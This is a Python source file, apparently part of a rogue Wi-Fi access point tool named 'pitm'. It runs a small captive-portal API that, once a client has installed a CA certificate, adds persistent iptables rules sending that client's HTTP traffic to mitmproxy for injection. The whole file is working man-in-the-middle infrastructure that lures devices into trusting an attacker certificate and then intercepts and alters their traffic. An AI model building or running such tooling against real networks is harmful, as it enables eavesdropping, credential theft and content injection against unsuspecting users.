#!/usr/bin/env python3
"""Captive portal API: after CA install, stop portal redirect and send HTTP through mitm.
Activated IPs are persisted to disk and re-applied on every start (survives reboot).
"""
from __future__ import annotations

import json
import os
import subprocess
import time
from http.server import BaseHTTPRequestHandler, HTTPServer

ACTIVATED_FILE = "/var/lib/pitm/activated_ips.json"
os.makedirs("/var/lib/pitm", exist_ok=True)

AP_IF = os.environ.get("AP_IF", "wlan0")
AP_SUBNET = os.environ.get("AP_SUBNET", "192.168.50")
MITM_PORT = os.environ.get("MITM_PORT", "8080")


def load_activated() -> set[str]:
    try:
        with open(ACTIVATED_FILE) as f:
            data = json.load(f)
            return set(data) if isinstance(data, list) else set()
    except Exception:
        return set()


def save_activated(ips: set[str]) -> None:
    tmp = ACTIVATED_FILE + ".tmp"
    with open(tmp, "w") as f:
        json.dump(sorted(ips), f)
    os.replace(tmp, ACTIVATED_FILE)


def mark_ip(ip: str) -> None:
    """Skip captive portal; send this client's HTTP to mitmproxy for injection."""
    if not ip.startswith(AP_SUBNET + "."):
        return
    # Insert at top: this client port 80 → mitm (before default portal redirect)
    check = subprocess.run(
        [
            "iptables", "-t", "nat", "-C", "PREROUTING",
            "-i", AP_IF, "-s", ip, "-p", "tcp", "--dport", "80",
            "-j", "REDIRECT", "--to-port", str(MITM_PORT),
        ],
        capture_output=True,
    )
    if check.returncode != 0:
        subprocess.run(
            [
                "iptables", "-t", "nat", "-I", "PREROUTING", "1",
                "-i", AP_IF, "-s", ip, "-p", "tcp", "--dport", "80",
                "-j", "REDIRECT", "--to-port", str(MITM_PORT),
            ],
            capture_output=True,
        )
    ips = load_activated()
    ips.add(ip)
    save_activated(ips)


def restore_all() -> int:
    """Re-apply every saved activated IP into iptables. Returns count restored."""
    n = 0
    for ip in load_activated():
        mark_ip(ip)
        n += 1
    return n


class Handler(BaseHTTPRequestHandler):
    def log_message(self, fmt, *args):
        pass

    def _cors(self):
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Content-Type")

    def do_OPTIONS(self):
        self.send_response(204)
        self._cors()
        self.end_headers()

    def do_GET(self):
        path = self.path.split("?")[0]
        client = self.headers.get("X-Real-IP") or self.client_address[0]
        if path == "/status":
            body = json.dumps({
                "ip": client,
                "activated": client in load_activated(),
                "ts": int(time.time()),
            })
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self._cors()
            self.end_headers()
            self.wfile.write(body.encode())
            return
        self.send_response(404)
        self.end_headers()

    def do_POST(self):
        path = self.path.split("?")[0]
        client = self.headers.get("X-Real-IP") or self.client_address[0]
        length = int(self.headers.get("Content-Length", 0))
        if length:
            self.rfile.read(length)
        if path == "/activate":
            mark_ip(client)
            body = json.dumps({
                "ok": True,
                "ip": client,
                "message": "portal disabled; HTTP now through mitm",
            })
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self._cors()
            self.end_headers()
            self.wfile.write(body.encode())
            return
        self.send_response(404)
        self.end_headers()


if __name__ == "__main__":
    restored = restore_all()
    if restored:
        print(f"restored {restored} activated client(s)", flush=True)
    HTTPServer(("127.0.0.1", 8090), Handler).serve_forever()
